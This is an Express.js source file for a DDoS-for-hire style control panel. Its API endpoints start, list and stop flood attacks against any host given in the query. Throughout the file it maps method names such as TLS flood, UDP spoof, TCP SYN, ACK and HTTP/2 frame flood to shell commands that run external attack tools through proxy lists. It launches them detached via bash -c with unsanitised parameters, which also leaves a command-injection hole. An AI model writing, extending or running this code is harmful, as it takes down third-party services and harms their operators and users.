'use strict';

const express = require('express');
const { spawn } = require('child_process');

const app = express();
const port = 8080;
const API_KEY = 'yeah';

const methods = {
  FLOOD: 'flood.js',
  PRIVZ: 'priv-z',
  TCPSYN: 'coli',
  TLS: 'tls.js',
  TLSV2: 'tlsv2.js',
  TLSV3: 'tlsv3.js',
  UDPBYPASS: 'spoof',
  FLOODV2: 'm-flood.js',
  H2FRAME: 'frame.js',
  HTTPS: 'https.js',
  SCRAPE: 'sc.js',
  BROWSER: 'browser.js',
  UDPGBPS: 'new',
  UDPPPS: 'new',
  FLH: 'flh',
  FLOODX: 'floodx.js',
  ACK: 'ack',
  TCPBYPASS: 'tcp',
  UDPHEX: 'hex',
};

// pid -> { child, method, host, startedAt }
const activeProcesses = new Map();

function generateCommand(method, host, time, port) {
  switch (method) {
    case 'TLS':       return `node tls.js ${host} ${time} 4 proxy.txt 32`;
    case 'UDPBYPASS':     return `./spoof ${host} ${port} ${time} 32`;
    case 'FLOOD':     return `node flood.js ${host} ${time} 50 4 proxy.txt`;
    case 'FLOODX':    return `node floodx.js ${host} ${time} 8 3 proxy.txt`;
    case 'FLOODV2':   return `node m-flood.js ${host} ${time} 32 4 proxy.txt --full`;
    case 'H2FRAME':   return `node frame.js ${host} ${time} 64 4 proxy.txt --full`;
    case 'TCPSYN':    return `./coli ${host} ${port} 16 ${time}`;
    case 'TLSV2':     return `node tlsv2.js ${host} ${time} 64 4 proxy.txt`;
    case 'HTRLS':     return `.node https.js ${host} ${time} 32 4 proxy.txt --bfm true --cache true`;
    case 'SCRAPE':    return `node sc.js`;
    case 'UDPGBPS':   return `./new ${host} ${port} ${time} 32 --bw`;
    case 'BROWSER':   return `node browser.js ${host} ${time} 2 1 3`;
    case 'UDPPPS':    return `./new ${host} ${port} ${time} 32 --pps`;
    case 'FLH':       return `./flh ${host} ${time} 32 4 proxy.txt --origin-kill`;
    case 'PRIVZ':     return `./priv-z -target ${host} -time ${time} -rate 10000 -threads 512`;
    case 'ACK':       return `./ack ${host} ${port} ${time} 4`;
    case 'TCPBYPASS': return `./tcp ${host} ${port} ${time} 32`;
    case 'UDPHEX':    return `./hex ${host} ${port} ${time} 5`;
    default:          return null;
  }
}

function auth(req, res, next) {
  if (req.query.key !== API_KEY) {
    return res.status(401).json({ error: 'Invalid key' });
  }
  next();
}

// ===== START ATTACK =====
app.get('/api/attack', auth, (req, res) => {
  const { host, time, method } = req.query;

  if (!methods[method]) {
    return res.status(400).json({ error: 'Unknown method' });
  }
  if (!host || !time) {
    return res.status(400).json({ error: 'host and time are required' });
  }

  const port = req.query.port ? parseInt(req.query.port, 10) : 80;
  const command = generateCommand(method, host, time, port);
  if (!command) {
    return res.status(400).json({ error: 'Command not generated' });
  }

  let child;
  try {
    child = spawn('bash', ['-c', command], {
      detached: true,
      stdio: ['ignore', 'pipe', 'pipe'],
    });
  } catch (err) {
    return res.status(500).json({ error: 'Failed to spawn process', detail: err.message });
  }

  const pid = child.pid;
  activeProcesses.set(pid, {
    child,
    method: method.toUpperCase(),
    host,
    startedAt: Date.now(),
  });

  child.stdout.on('data', (d) => console.log(`[${pid}][${method}] stdout: ${d}`));
  child.stderr.on('data', (d) => console.error(`[${pid}][${method}] stderr: ${d}`));

  child.on('close', (code) => {
    console.log(`[${pid}][${method}] exited with code ${code}`);
    activeProcesses.delete(pid);
  });

  child.on('error', (err) => {
    console.error(`[${pid}][${method}] spawn error:`, err);
    activeProcesses.delete(pid);
  });

  child.unref();

  return res.json({ status: 'Attack initiated', pid, host, time, method });
});

// ===== STOP =====
app.get('/api/stop', auth, (req, res) => {
  const { method } = req.query;
  const targetMethod = method ? method.toUpperCase() : null;
  const killed = [];

  for (const [pid, data] of activeProcesses) {
    if (targetMethod && data.method !== targetMethod) continue;
    try {
      data.child.kill('SIGKILL');
      killed.push(pid);
    } catch (err) {
      console.error(`Failed to kill ${pid}:`, err.message);
    }
    activeProcesses.delete(pid);
  }

  return res.json({
    status: targetMethod ? `Stopped ${targetMethod}` : 'All attacks stopped',
    method: targetMethod || 'ALL',
    killed,
    count: killed.length,
  });
});

// ===== STATUS =====
app.get('/api/status', auth, (req, res) => {
  const list = [];
  for (const [pid, data] of activeProcesses) {
    list.push({
      pid,
      method: data.method,
      host: data.host,
      startedAt: data.startedAt,
      running: Math.floor((Date.now() - data.startedAt) / 1000) + 's',
    });
  }
  return res.json({ total: list.length, processes: list });
});

app.listen(port, () => {
  console.log(`Server running at http://localhost:${port}`);
});
